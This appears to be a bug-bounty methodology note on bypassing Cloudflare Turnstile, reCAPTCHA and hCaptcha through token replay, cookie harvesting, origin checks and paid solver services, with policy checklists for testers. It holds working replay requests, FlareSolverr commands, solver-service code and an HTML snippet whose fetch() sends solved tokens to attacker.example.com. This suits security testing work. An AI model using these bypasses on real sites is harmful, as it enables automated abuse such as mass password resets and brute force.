# CAPTCHA / Cloudflare Turnstile Bypass

## Overview

2024–2026 CAPTCHA landscape:
- **Cloudflare Turnstile** — free for CF customers; most common
- **Google reCAPTCHA v2/v3** — v3 is invisible scoring
- **hCaptcha** — CF's old default; still on legacy deployments
- **Arkose Labs (FunCaptcha)** — image puzzle; LinkedIn, Roblox
- **DataDome / PerimeterX / Akamai BotMan** — broader bot defense surfacing CAPTCHA at end

Bypass approaches (legitimacy order for bug bounty):

1. Token replay — observe issued token, replay with different body
2. Token reuse across endpoints — solve on low-stakes, replay on high-stakes
3. `cf_clearance` cookie persistence
4. Hidden-iframe / direct widget invocation (sitekey origin not enforced)
5. Solver services (2Captcha etc.) — **usually out of scope; verify program policy first**

## Indicators

- Request body has `cf-turnstile-response`, `g-recaptcha-response`, `h-captcha-response`
- `cf-chl-` cookies indicate CF challenge
- 403 with `cf-mitigated` header → CF challenge active
- DataDome `dd_cookie_test_*`, PerimeterX `_pxhd`, Akamai `bm_sz`

## Variant 1: Token Replay

Most common bypass. Token valid if backend doesn't bind to: request body hash, session ID, IP, timestamp < 5-minute TTL.

```
1. Solve CAPTCHA legitimately in browser.
2. Capture request in Caido — note cf-turnstile-response value.
3. Replay with different body (different target email, different action).
4. 200 OK = CAPTCHA is decorative.
```

Caido replay:
```http
POST /password-reset HTTP/2
Host: app.target.example.com
Content-Type: application/json

{"email":"victim@target.example.com","cf-turnstile-response":"<token-from-attacker-solve>"}
```

## Variant 2: Token Reuse Across Endpoints

Same Turnstile secret key across endpoints → token from newsletter signup valid on password reset. Tests if `expected_action` is weakly or not enforced.

## Variant 3: cf_clearance Cookie Persistence

Bound to IP + UA + browser fingerprint — but enforcement inconsistent. Tools:
- `cf-clearance-scraper` — Playwright-based harvest
- `FlareSolverr` — containerized Chrome via undetected-chromedriver

```bash
docker run -d --name flaresolverr -p 8191:8191 ghcr.io/flaresolverr/flaresolverr:latest

curl -L -X POST 'http://localhost:8191/v1' \
  -H 'Content-Type: application/json' \
  --data-raw '{"cmd":"request.get","url":"https://target.example.com/","maxTimeout":60000}'
# Response includes cf_clearance — extract and pin in Caido
```

**Note:** automated CAPTCHA scraping is out of policy for most programs. Read brief first.

## Variant 4: Hidden-Iframe Turnstile Invocation

Turnstile renders in iframe. If verifier doesn't enforce `Origin`/`Referer`, attacker embeds widget on their domain:

```html
<script src="https://challenges.cloudflare.com/turnstile/v0/api.js" async defer></script>
<div class="cf-turnstile" data-sitekey="SAME-AS-TARGET" data-callback="onSolved"></div>
<script>
function onSolved(token) {
  fetch('https://attacker.example.com/log?t=' + token);
}
</script>
```

Solve at attacker's pace, replay token against target. Bug is target's verifier not enforcing origin.

## Variant 5: Sitekey-on-Wrong-Domain (reCAPTCHA / hCaptcha)

Same concept — sitekey is public. If verifier doesn't check `hostname` in verification API response:

```python
r = requests.post("https://www.google.com/recaptcha/api/siteverify", data={
    "secret": "ATTACKER-DOESNT-HAVE-SECRET-BUT-VERIFIER-RESPONSE-WILL-INCLUDE-HOSTNAME",
    "response": token
})
# r.json() => {"success": true, "hostname": "attacker.example.com", ...}
# If backend ignores .hostname → bypass
```

Bug is server-side: backend must reject responses where `hostname` ≠ expected.

## Variant 6: Solver Services (Policy-Sensitive)

2Captcha, Anti-Captcha, CapSolver, NopeCHA:

```python
import requests, time
api = "abc123key"
sitekey = "0xWHATEVER"
target = "https://target.example.com/login"

r = requests.post(f"http://2captcha.com/in.php?key={api}&method=turnstile&sitekey={sitekey}&pageurl={target}")
captcha_id = r.text.split('|')[1]
time.sleep(20)
while True:
    r = requests.get(f"http://2captcha.com/res.php?key={api}&action=get&id={captcha_id}")
    if r.text.startswith('OK|'): break
    time.sleep(5)
token = r.text.split('|')[1]
```

**Read program scope before using.** Document cost ($0.001–$0.003/solve) as part of impact.

## Caido Workflow

Token replay (most legitimate):
1. Configure Caido to log CAPTCHA-protected endpoint.
2. Solve once in browser, capture token via Caido HTTP history.
3. Replayer → modify body → confirm replay works.

## Within-Program-Policy Checklist

- [ ] Read program brief — allows CAPTCHA bypass testing?
- [ ] Use replay-based and binding-based tests first
- [ ] Cookie persistence / scraping only when testing binding bug (not unlimited automation)
- [ ] Avoid solver services unless explicitly permitted
- [ ] Demonstrate 1–2 bypassed actions; don't run full attack at scale

## Key Takeaways

- Token replay most common bypass — backends fail to bind tokens to body, session, IP, or action.
- Sitekey origin enforcement is server-side; missing origin check = solve at attacker's pace.
- `cf_clearance` persists if fingerprint binding absent; FlareSolverr productizes harvest.
- Solver services bypass everything but are policy-sensitive.
- Bypass is enabler — underlying abuse (account enum, mass reset, brute force) is the report.
